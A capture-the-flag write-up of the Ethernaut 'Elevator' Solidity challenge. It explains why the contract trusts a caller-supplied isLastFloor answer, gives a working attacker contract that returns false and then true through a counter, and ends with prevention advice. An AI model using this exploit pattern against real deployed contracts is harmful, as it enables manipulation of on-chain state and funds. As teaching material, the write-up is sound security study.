# [Challenge 11: Elevator](https://ethernaut.openzeppelin.com/level/0x6DcE47e94Fa22F8E2d8A7FDf538602B1F86aBFd2)

The goal of this challenge is to reach the top of the building (i.e. trick the contract to set `top` to `true`).
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Building {
    function isLastFloor(uint256) external returns (bool);
}

contract Elevator {
    bool public top;
    uint256 public floor;

    function goTo(uint256 _floor) public {
        Building building = Building(msg.sender);

        if (!building.isLastFloor(_floor)) {
            floor = _floor;
            top = building.isLastFloor(floor);
        }
    }
}
```

## 1. Understand.
It took me some time to reason about the contract's logic, but eventually I came up with an understanding.

The contract aims to prevent getting to the last floor (i.e. setting `top` to `true`) by double-checking `isLastFloor` function. The condition passes if `_floor` is not the last floor (`not false` i.e. `true` inside `if`) and is supposed to set `top` to `false` (since `isLastFloor` is supposed to be `false` after passing the requirement).

The `isLastFloor` check happens inside a side contract, which interface is implemented in the instance.

## 2. Hypothesize.
So, the main problem for me here is that double-check of `isLastFloor`: it should initially be `false` to bypass the requirement and then become `true` (to set `top` to `true`) and solve the challenge. 

*But it's kinda contradictory, because we operate with the same `floor` value, right?*

Yes, if only `isLastFloor` operates as *expected*. And this is basically the main vulnerability here -- reliance on the third party trustworthiness.

So, I need to make such `isLastFloor` function that would give `false` on the first call, and `true` on the second one no matter the `floor` argument. The most convenient and simple way would be the implementation of a *ghost variable*, e.g. `counter`, that would increment after each call and which value would define the output of `isLastFloor`.

**The attack is:**
1. Set `counter` to `0`;
2. Implement `isLastFloor` and make the output `false` if `counter == 0` and `true` if `counter == 1`.

## 3. Attack.
**Step 0: Arrange**

I need to call `goTo` to initiate the interaction, so I have to set up a simple interface:
```solidity
interface ITarget {
    function goTo(uint256) external;
}
```

declare it:
```solidity
ITarget public target;

constructor(address targetAddress) {
    target = ITarget(targetAddress);
}
```

and call the function:
```solidity
function callGoTo(uint256 _floor) external {
    target.goTo(_floor);
}
```

**Step 1: Counter**
```solidity
uint256 public counter = 0;
```

**Step 2: Last Floor**
```solidity
function isLastFloor(uint256) external returns (bool) {
    if (counter == 0) {
        counter++;
        return false;
    } else return true;
}
```

That's it. After I `callGoTo`, `Elevator` will call `isLastFloor` for the first time and bypass the requirement, and on the second call `top` will be set to `true`.

### **Challenge solved.**

P.S. My contract is deployed at [`0x19880eFeE5885d28e07D3683667267691FE93B38`](https://sepolia.etherscan.io/address/0x19880eFeE5885d28e07D3683667267691FE93B38).

## 4. Prevent.
As we've seen many times in Ethernaut's challenges, the reliance on the second- and third-party trustworthiness is a very common vulnerability, and the lack of security or a very weak one is the main reason why those contracts are prone to breaking.

This one is not an exeption. A third party is given the opportunity to modify the state without proper security mechanisms. Indeed, this true-false flip was kinda tricky at the beginning, but it took just a couple of lines of code to break, so it definitely cannot be considered a decent security measure.

The recommendation here would be:
1. Either restrict such external contract's functions to `view` or even `pure` to prevent state modifications on the core Solidity level;
2. Or simply do not rely on such mechanics and define your own internally, with fully controlled logic and predictable behaviour;
3. Or, if you really need it, work directly with your own external contract imported at the top of the current one and avoid any unknown and unpredictable third party behaviour. 

## 5. What I learned.
I'd say that, although there's been nothing revolutionary new for me here, the experience of working with a contract that relies on another contract's interface was intriguing for me. The confusion at the beginning and solving this true-false puzzle was interesting, and the fact that I needed to come up with my own solution on how to implement the logic inside a potentially malicious function was funny and useful :)